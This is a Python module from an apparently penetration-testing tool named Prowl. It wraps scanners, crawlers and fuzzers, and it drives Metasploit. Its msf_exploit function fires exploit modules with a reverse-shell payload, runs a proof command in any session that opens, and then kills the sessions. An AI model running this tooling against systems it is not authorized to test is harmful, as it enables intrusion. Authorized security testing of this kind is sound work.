"""
External tool layer for Prowl.

Prowl orchestrates real, best-in-class open source security tools. This module is
the single place that knows how to find them on the system and run them, and it
normalizes their output into Prowl's own shapes. When a tool is not installed, the
caller falls back to the built-in Python baseline, so Prowl still works with
nothing installed and gets stronger as tools are added.

The autonomous deployment (Docker image) ships these tools preinstalled. The same
code also works if the tools are simply present on the host.
"""

from __future__ import annotations

import json
import os
import re
import shutil
import signal
import subprocess
import tempfile
import threading

# The open source tools Prowl knows how to drive, and what each one is for.
TOOL_BINARIES = {
    "webanalyze": "Technology fingerprinting (Wappalyzer engine)",
    "httpx": "HTTP probing",
    "katana": "Crawling and endpoint discovery",
    "nuclei": "Vulnerability templates",
    "ffuf": "Fuzzing, content and admin discovery",
    "subfinder": "Subdomain discovery",
    "dnsx": "DNS toolkit",
    "sqlmap": "SQL injection",
    "wpscan": "WordPress scanning",
    "feroxbuster": "Recursive content discovery (hidden directories and files)",
    "arjun": "Hidden HTTP parameter discovery",
    "nmap": "Server-side surface: open ports, services and versions",
}


def which(name: str):
    return shutil.which(name)


def available() -> dict:
    """Return {tool_name: bool} for every tool Prowl can use."""
    return {name: bool(which(name)) for name in TOOL_BINARIES}


def available_names() -> list:
    return [name for name, ok in available().items() if ok]


def _run(cmd, timeout=120, input_text=None):
    try:
        p = subprocess.run(
            cmd, capture_output=True, text=True, timeout=timeout, input=input_text
        )
        return p.returncode, p.stdout, p.stderr
    except (subprocess.TimeoutExpired, FileNotFoundError, OSError) as exc:
        return 1, "", str(exc)


# ---- webanalyze (the Wappalyzer engine) ----

def webanalyze_fingerprint(url: str, timeout=60):
    """Run webanalyze and return a list of technologies in Prowl's shape, or None."""
    if not which("webanalyze"):
        return None
    code, out, _ = _run(
        ["webanalyze", "-host", url, "-output", "json", "-silent"], timeout=timeout
    )
    if not out:
        return None
    return _parse_webanalyze(out)


def _parse_webanalyze(out: str):
    out = out.strip()
    techs = []
    try:
        techs = _extract_matches(json.loads(out))
    except json.JSONDecodeError:
        # Some builds emit one JSON object per line.
        for line in out.splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                techs += _extract_matches(json.loads(line))
            except json.JSONDecodeError:
                continue
    return techs or None


def _extract_matches(obj):
    res = []
    matches = obj.get("matches") or obj.get("apps") or []
    for m in matches:
        name = m.get("app_name") or m.get("name") or m.get("app")
        if not name:
            continue
        cats = []
        for c in m.get("categories") or []:
            if isinstance(c, dict):
                label = c.get("name") or c.get("category")
            else:
                label = str(c)
            if label:
                cats.append(label)
        res.append({
            "name": name,
            "version": (m.get("version") or None),
            "categories": cats,
            "confidence": "high",
            "source": "webanalyze",
        })
    return res


# ---- katana (crawling and endpoint discovery) ----

def katana_crawl(url: str, depth=2, timeout=150, cookie="", jsparse=False):
    """Crawl the target and return a de-duplicated list of discovered URLs, or None.
    An optional session cookie lets the crawl follow pages behind a login. With
    `jsparse`, katana also reads endpoints hard-coded in the site's JavaScript (-jc),
    which surfaces API routes a plain crawl misses, without rendering a browser."""
    if not which("katana"):
        return None
    cmd = ["katana", "-u", url, "-jsonl", "-silent",
           "-d", str(depth), "-c", "10", "-timeout", "10", "-rl", "120"]
    if jsparse:
        cmd.append("-jc")
    return _katana_run(cmd, cookie, timeout)


def subfinder_run(domain: str, timeout=120):
    """Passive subdomain discovery: query public sources (never the target itself)
    for subdomains of `domain`, and return them, or None. Silent toward the target."""
    if not which("subfinder") or not domain:
        return None
    code, out, _ = _run(["subfinder", "-d", domain, "-silent"], timeout=timeout)
    if not out:
        return None
    subs, seen = [], set()
    for line in out.splitlines():
        line = line.strip().lower()
        if line and "." in line and line not in seen:
            seen.add(line)
            subs.append(line)
    return subs or None


# ---- nmap (server-side surface: ports, services, versions) ----

# Scan intensities, quiet to loud. Every mode is -Pn (the host is already known up)
# and single-host only; the engine never points nmap at a range.
_NMAP_MODES = {
    "rapide":   ["-sV", "--top-ports", "1000"],
    "standard": ["-sV", "-sC"],
    "complet":  ["-sV", "-p-"],
}
_NMAP_TIMEOUT = {"rapide": 240, "standard": 360, "complet": 900}


def nmap_scan(host: str, mode="rapide", timeout=None):
    """Scan a single host's open ports and identify the service and version on each.
    Returns a list of service dicts, or None. Bounded by an nmap host-timeout as well
    as the outer process timeout, so even the full-range mode cannot run away."""
    import xml.etree.ElementTree as ET

    if not which("nmap") or not host:
        return None
    flags = _NMAP_MODES.get(mode, _NMAP_MODES["rapide"])
    timeout = timeout or _NMAP_TIMEOUT.get(mode, 240)
    host_to = max(60, timeout - 30)
    # --max-rate / --max-retries cap how fast and how many packets fly at once, so a
    # scan (especially the full-port mode) can't exhaust the NAT/conntrack table of a
    # gateway the engine sits behind. -T3 keeps the timing gentle for the same reason.
    cmd = ["nmap", "-Pn", "-T3", "--max-rate", "300", "--max-retries", "2",
           "--host-timeout", f"{host_to}s", *flags, "-oX", "-", host]
    code, out, _ = _run(cmd, timeout=timeout)
    if not out:
        return None
    try:
        root = ET.fromstring(out)
    except ET.ParseError:
        return None

    services = []
    for port in root.findall(".//port"):
        state = port.find("state")
        if state is None or state.get("state") != "open":
            continue
        sv = port.find("service")
        scripts = [{"id": s.get("id"), "output": (s.get("output") or "").strip()}
                   for s in port.findall("script") if s.get("output")]
        services.append({
            "port": int(port.get("portid")),
            "proto": port.get("protocol") or "tcp",
            "service": (sv.get("name") if sv is not None else "") or "unknown",
            "product": (sv.get("product") if sv is not None else "") or "",
            "version": (sv.get("version") if sv is not None else "") or "",
            "tunnel": (sv.get("tunnel") if sv is not None else "") or "",
            "scripts": scripts,
        })
    services.sort(key=lambda s: s["port"])
    return services or None


def _katana_run(cmd, cookie, timeout):
    if cookie:
        cmd = cmd + ["-H", f"Cookie: {cookie}"]
        # Never crawl logout/sign-out links while authenticated: following one would
        # destroy the very session the scan depends on.
        cmd = cmd + ["-cos", r"logout|log-out|logoff|signout|sign-out|deconnexion|disconnect|destroy_session"]
    code, out, _ = _run(cmd, timeout=timeout)
    if not out:
        return None
    seen, urls = set(), []
    for line in out.splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
        except json.JSONDecodeError:
            continue
        ep = _katana_endpoint(obj)
        if ep and ep not in seen:
            seen.add(ep)
            urls.append(ep)
    return urls or None


def _chrome_path():
    for name in ("chromium", "chromium-browser", "chromium-headless-shell",
                 "google-chrome", "google-chrome-stable", "chrome"):
        if which(name):
            return name
    return None


def _kill_group(p):
    """Force-kill a process and every child it spawned (its process group), so a
    headless Chromium can never linger and starve the host. Safe to call twice."""
    try:
        os.killpg(os.getpgid(p.pid), signal.SIGKILL)
    except (ProcessLookupError, PermissionError, OSError):
        try:
            p.kill()
        except Exception:
            pass
    try:
        p.wait(timeout=5)
    except Exception:
        pass


def katana_headless(url: str, depth=1, timeout=100, cookie=""):
    """Headless (JS-rendering) crawl: launches a real browser so client-side routes
    in SPA frameworks (Vue, React, Angular) are discovered. Heavy and best-effort.

    Isolation is the whole point here: the browser runs in its own process group,
    the output is streamed and kept even if the run is cut short, and the entire
    group is killed at the end whether it finished or timed out, so nothing is left
    running. On a constrained host it may time out and return little; it will never
    leave processes behind. Returns extra URLs, or None."""
    if not which("katana") or not _chrome_path():
        return None
    cmd = ["katana", "-u", url, "-jsonl", "-silent",
           "-d", str(depth), "-c", "2", "-timeout", "10", "-rl", "120",
           "-headless", "-no-sandbox", "-jc"]
    if cookie:
        cmd += ["-H", f"Cookie: {cookie}",
                "-cos", r"logout|log-out|logoff|signout|sign-out|deconnexion|disconnect|destroy_session"]
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                             text=True, start_new_session=True)
    except (OSError, ValueError):
        return None
    lines = []

    def _reader():
        try:
            for line in p.stdout:
                lines.append(line)
        except Exception:
            pass

    th = threading.Thread(target=_reader, daemon=True)
    th.start()
    try:
        p.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        pass
    _kill_group(p)
    th.join(timeout=3)

    seen, urls = set(), []
    for line in lines:
        line = line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
        except json.JSONDecodeError:
            continue
        ep = _katana_endpoint(obj)
        if ep and ep not in seen:
            seen.add(ep)
            urls.append(ep)
    return urls or None


def _katana_endpoint(obj):
    req = obj.get("request") or {}
    return req.get("endpoint") or obj.get("endpoint") or obj.get("url")


# ---- Metasploit (exploitation back-end) ----
# Metasploit is bundled in the autonomous image. The exploitation brick (Pounce) is
# gated by the explicit per-step confirmations in the UI (resolve -> check -> launch):
# nothing fires without a deliberate click, so that is the safety, not an on/off flag.

def msf_enabled():
    """Whether Metasploit is available to drive. True when msfconsole is present, which
    it is in the autonomous image."""
    return which("msfconsole") is not None


def _msf_run_console(commands, timeout=120):
    """Run a short, non-interactive msfconsole session (-q -x) and return its stdout,
    or None. `commands` is a list of console commands; an `exit` is appended."""
    if not msf_enabled():
        return None
    script = "; ".join(list(commands) + ["exit"])
    code, out, _ = _run(["msfconsole", "-q", "-n", "-x", script], timeout=timeout)
    return out or None


_MSF_MODULE_RE = re.compile(r"\b((?:exploit|auxiliary)/[a-z0-9_]+/[a-z0-9_./-]+)", re.I)


def msf_search(cve, timeout=90):
    """Search Metasploit for exploit modules that reference a CVE. Returns a list of
    module paths (most capable first as msf orders them), or None."""
    if not msf_enabled() or not cve:
        return None
    num = cve.upper().replace("CVE-", "")
    out = _msf_run_console([f"search cve:{num} type:exploit"], timeout=timeout)
    if not out:
        return None
    seen, mods = set(), []
    for line in out.splitlines():
        m = _MSF_MODULE_RE.search(line)
        if m:
            mod = m.group(1)
            if mod not in seen:
                seen.add(mod)
                mods.append(mod)
    return mods or None


def msf_check(module, host, port, timeout=200):
    """Run a module's `check` against a target: Metasploit verifies whether the host
    is exploitable, without launching a payload. Returns {verdict, output} where
    verdict is vulnerable / safe / unknown, or None if msfconsole is absent."""
    if not msf_enabled() or not module or not host:
        return None
    cmds = [f"use {module}", f"set RHOSTS {host}"]
    if port:
        cmds.append(f"set RPORT {port}")
    cmds.append("check")
    out = _msf_run_console(cmds, timeout=timeout) or ""
    low = out.lower()
    if "the target is vulnerable" in low or "appears to be vulnerable" in low or "is vulnerable" in low:
        verdict = "vulnerable"
    elif ("not vulnerable" in low or "not be exploited" in low or "target is safe" in low
          or "not exploitable" in low):
        verdict = "safe"
    else:
        verdict = "unknown"
    return {"verdict": verdict, "output": out.strip()}


def _detect_lhost(target_host):
    """Best-effort local IP the target would reach us on: open a UDP socket toward the
    target and read back the local address the OS would use. No packet is actually sent,
    so it is silent. Returns the IP string, or None if it cannot be determined."""
    if not target_host:
        return None
    try:
        import socket
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect((target_host, 9))
            return s.getsockname()[0]
        finally:
            s.close()
    except Exception:
        return None


_MSF_SESSION_RE = re.compile(r"session \d+ opened", re.I)


def msf_exploit(module, host, port, lhost, lport=4444, proof_cmd="id", payload=None, timeout=360):
    """Launch an exploit module for real against the authorized target. Fires the module
    with an auto-detected LHOST and a reverse payload, waits for a session, runs one proof
    command in it, then kills every session so none dangles after the call. Returns
    {opened, output} or None when Metasploit is absent. This is the loudest thing Prowl does."""
    if not msf_enabled() or not module or not host or not lhost:
        return None
    cmds = [f"use {module}", f"set RHOSTS {host}"]
    if port:
        cmds.append(f"set RPORT {port}")
    cmds += [f"set LHOST {lhost}", f"set LPORT {lport}", "set ExitOnSession false"]
    if payload:
        cmds.append(f"set PAYLOAD {payload}")
    # run -z fires the exploit and backgrounds any session instead of dropping into it.
    cmds.append("run -z")
    cmds.append(f"sessions -C {proof_cmd}")   # run the proof command on any shell that opened
    cmds.append("sessions -K")                # kill all sessions so nothing lingers
    out = _msf_run_console(cmds, timeout=timeout) or ""
    low = out.lower()
    opened = bool(_MSF_SESSION_RE.search(out)) or "command shell session" in low or "meterpreter session" in low
    return {"opened": opened, "output": out.strip()}


# ---- exploitation correlation index (finding -> Metasploit module) ----
# A small, versioned catalog that maps a finding straight to its module, keyed by CVE and
# by detected technology, so Prowl does not have to live-search Metasploit every time and
# can map a service or component to a module even when a live search is slow or offline.

_EXPLOIT_INDEX = None


def _load_exploit_index():
    global _EXPLOIT_INDEX
    if _EXPLOIT_INDEX is None:
        try:
            p = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                             "catalog", "exploits.json")
            with open(p, encoding="utf-8") as f:
                _EXPLOIT_INDEX = json.load(f)
        except Exception:
            _EXPLOIT_INDEX = {}
    return _EXPLOIT_INDEX


def modules_for_cve(cve):
    """Metasploit modules the index maps to this CVE, or []."""
    if not cve:
        return []
    return list(_load_exploit_index().get("by_cve", {}).get(cve.upper(), []))


def modules_for_tech(product, version=""):
    """Metasploit modules the index maps to a detected technology. A version key of "*"
    matches any version; otherwise the detected version must start with the key."""
    if not product:
        return []
    entry = _load_exploit_index().get("by_tech", {}).get(str(product).lower())
    if not entry:
        return []
    mods = []
    for vkey, mlist in entry.items():
        if vkey == "*" or (version and str(version).startswith(vkey)):
            for m in mlist:
                if m not in mods:
                    mods.append(m)
    return mods


def modules_for_service(service="", port="", product=""):
    """Metasploit modules the index maps to an open service, by service name and by port.
    This is what catches a target whose version yields no usable CVE: the open service is
    still a real attack surface (e.g. an FTP service on a non-standard port maps to the
    FTP modules). Returns modules by service name first, then by port, de-duplicated."""
    idx = _load_exploit_index()
    mods = []
    # Product first (more specific, e.g. "proftpd"), then the generic service name ("ftp").
    for key in (str(product or "").lower(), str(service or "").lower()):
        for m in idx.get("by_service", {}).get(key, []):
            if m not in mods:
                mods.append(m)
    for m in idx.get("by_port", {}).get(str(port or ""), []):
        if m not in mods:
            mods.append(m)
    return mods


# ---- feroxbuster (recursive content discovery) and arjun (hidden parameters) ----
# These power the "noisy" discovery tier: they actively brute-force paths and
# parameters, so they are opt-in and kept tightly bounded (short wordlist, capped
# threads, hard time limit) to stay safe on a small host.

def feroxbuster_scan(url: str, cookie="", timeout=200, extended=False):
    """Brute-force hidden directories and files under the target, return the URLs
    that responded, or None. Bounded so it cannot run away on a small VM: capped
    threads and a hard internal time limit. `extended` swaps the short built-in list
    for a much larger one (thousands of paths) and stays shallow to contain the cost."""
    if not which("feroxbuster"):
        return None
    name = "extended.txt" if extended else "common.txt"
    wordlist = os.path.join(_WORDLIST_DIR, name)
    if not os.path.exists(wordlist):
        return None
    depth = "1" if extended else "2"
    time_limit = "330s" if extended else "150s"
    # --rate-limit caps requests/second so a big wordlist can't flood the NAT/conntrack
    # table of a gateway the engine sits behind (which starves the host of connections).
    cmd = ["feroxbuster", "-u", url, "-w", wordlist, "--silent", "-k",
           "-t", "20", "--rate-limit", "100", "-d", depth, "--timeout", "7",
           "--time-limit", time_limit, "-s", "200,204,301,302,307,401,403,405"]
    if cookie:
        cmd += ["-H", f"Cookie: {cookie}"]
    code, out, _ = _run(cmd, timeout=timeout)
    if not out:
        return None
    seen, urls = set(), []
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("http") and line not in seen:
            seen.add(line)
            urls.append(line)
    return urls or None


def arjun_scan(url: str, cookie="", timeout=90):
    """Discover hidden HTTP query parameters the page quietly accepts, return their
    names, or None. One endpoint per call; kept short so it stays light."""
    if not which("arjun"):
        return None
    out = tempfile.NamedTemporaryFile("w", suffix=".json", delete=False)
    out.close()
    cmd = ["arjun", "-u", url, "-oJ", out.name, "-q", "-t", "10"]
    if cookie:
        cmd += ["--headers", f"Cookie: {cookie}"]
    try:
        _run(cmd, timeout=timeout)
        with open(out.name, encoding="utf-8") as fh:
            data = json.load(fh)
        params, seen = [], set()
        for info in data.values():
            for p in (info.get("params") or []):
                if p and p not in seen:
                    seen.add(p)
                    params.append(p)
        return params or None
    except (OSError, json.JSONDecodeError, ValueError):
        return None
    finally:
        try:
            os.remove(out.name)
        except OSError:
            pass


# ---- nuclei (template-based detection) ----

def nuclei_scan(targets, timeout=360, cookie=""):
    """Run a bounded, detection-oriented nuclei scan over one or more targets.

    `targets` is a URL or a list of URLs (the discovered surface). Returns a list
    of findings, or None. An optional session cookie lets the scan reach targets
    behind a login.
    """
    if not which("nuclei"):
        return None
    if isinstance(targets, str):
        targets = [targets]
    targets = [t for t in targets if t]
    if not targets:
        return None

    tf = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False, encoding="utf-8")
    try:
        tf.write("\n".join(targets))
        tf.close()
        cmd = ["nuclei", "-list", tf.name, "-jsonl", "-silent",
               "-severity", "low,medium,high,critical",
               "-tags", "misconfig,exposure,default-login,cve,disclosure,takeover",
               "-c", "50", "-rl", "200", "-timeout", "6", "-retries", "1",
               "-no-interactsh"]
        if cookie:
            cmd += ["-H", f"Cookie: {cookie}"]
        code, out, _ = _run(cmd, timeout=timeout)
    finally:
        try:
            os.unlink(tf.name)
        except OSError:
            pass
    if not out:
        return None
    return _parse_nuclei_jsonl(out, targets[0]) or None


def _parse_nuclei_jsonl(out, fallback_target):
    """Parse nuclei JSONL output into finding dicts."""
    res = []
    for line in (out or "").splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
        except json.JSONDecodeError:
            continue
        info = obj.get("info") or {}
        tags = info.get("tags") or []
        if isinstance(tags, str):
            tags = [t.strip() for t in tags.split(",") if t.strip()]
        ref = info.get("reference") or []
        if isinstance(ref, str):
            ref = [ref]
        res.append({
            "template_id": obj.get("template-id") or obj.get("templateID") or "",
            "name": info.get("name") or obj.get("template-id") or "nuclei finding",
            "severity": (info.get("severity") or "info").lower(),
            "tags": tags,
            "matched_at": obj.get("matched-at") or obj.get("host") or fallback_target,
            "description": (info.get("description") or "").strip(),
            "remediation": (info.get("remediation") or "").strip(),
            "reference": ref,
            "matcher": obj.get("matcher-name") or "",
            "extracted": obj.get("extracted-results") or [],
        })
    return res


def nuclei_replay(template_id, target, timeout=120, cookie=""):
    """Re-run a single nuclei template against one target, to confirm a Phase 1
    detection on demand. Returns parsed matches (possibly empty), or None if nuclei
    is absent or the inputs are missing. An optional session cookie lets the replay
    reach a target that sits behind a login."""
    if not which("nuclei") or not template_id or not target:
        return None
    cmd = ["nuclei", "-id", template_id, "-u", target, "-jsonl", "-silent",
           "-timeout", "6", "-retries", "1", "-no-interactsh"]
    if cookie:
        cmd += ["-H", f"Cookie: {cookie}"]
    _code, out, _err = _run(cmd, timeout=timeout)
    return _parse_nuclei_jsonl(out, target)


def nuclei_tags(tags, target, timeout=240, cookie=""):
    """Run every nuclei template carrying one of these tags against a target — the way
    to confirm a service when you know the software (e.g. tags=jenkins) rather than a
    specific CVE id, since nuclei's template coverage follows software, not CVSS score.
    Returns parsed matches (possibly empty), or None if nuclei is absent."""
    if not which("nuclei") or not tags or not target:
        return None
    cmd = ["nuclei", "-tags", tags, "-u", target, "-jsonl", "-silent",
           "-timeout", "6", "-retries", "1", "-no-interactsh"]
    if cookie:
        cmd += ["-H", f"Cookie: {cookie}"]
    _code, out, _err = _run(cmd, timeout=timeout)
    return _parse_nuclei_jsonl(out, target)


_WORDLIST_DIR = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                             "catalog", "wordlists")


def ffuf_fuzz(url, words_text="", timeout=150, max_words=2000):
    """Fuzz one position (marked FUZZ) in a URL with ffuf: the Intruder.

    Fires a wordlist at the FUZZ keyword and returns the responses that stand out
    (by status and size), with wildcard/catch-all responses auto-calibrated out.
    Uses the user's pasted words when given, otherwise the built-in list.
    """
    if not which("ffuf"):
        return {"ok": False, "error": "ffuf is not installed in this engine."}
    if "FUZZ" not in (url or ""):
        return {"ok": False, "error": "The URL must contain the FUZZ keyword to mark where to fuzz."}

    tmp_wl = None
    if words_text and words_text.strip():
        words = [w.strip() for w in words_text.splitlines() if w.strip()][:max_words]
        if not words:
            return {"ok": False, "error": "No words to fuzz with."}
        tmp_wl = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False, encoding="utf-8")
        tmp_wl.write("\n".join(words))
        tmp_wl.close()
        wordlist, count = tmp_wl.name, len(words)
    else:
        wordlist = os.path.join(_WORDLIST_DIR, "common.txt")
        try:
            with open(wordlist, encoding="utf-8") as fh:
                count = sum(1 for _ in fh)
        except OSError:
            return {"ok": False, "error": "Built-in wordlist is missing."}

    out = tempfile.NamedTemporaryFile("w", suffix=".json", delete=False)
    out.close()
    try:
        _run(
            ["ffuf", "-u", url, "-w", wordlist, "-ac",
             "-mc", "200,204,301,302,307,308,401,403,405,500",
             "-t", "40", "-timeout", "8", "-s", "-of", "json", "-o", out.name],
            timeout=timeout,
        )
        try:
            with open(out.name, encoding="utf-8") as fh:
                data = json.load(fh)
        except (OSError, json.JSONDecodeError):
            data = {}
        hits = []
        for r in data.get("results", []):
            hits.append({
                "payload": (r.get("input") or {}).get("FUZZ", ""),
                "status": r.get("status"),
                "length": r.get("length"),
                "words": r.get("words"),
                "lines": r.get("lines"),
                "url": r.get("url", ""),
            })
        hits.sort(key=lambda h: (h["status"] or 999, -(h["length"] or 0)))
        return {"ok": True, "tried": count, "hits": hits}
    finally:
        for p in filter(None, (tmp_wl.name if tmp_wl else None, out.name)):
            try:
                os.unlink(p)
            except OSError:
                pass
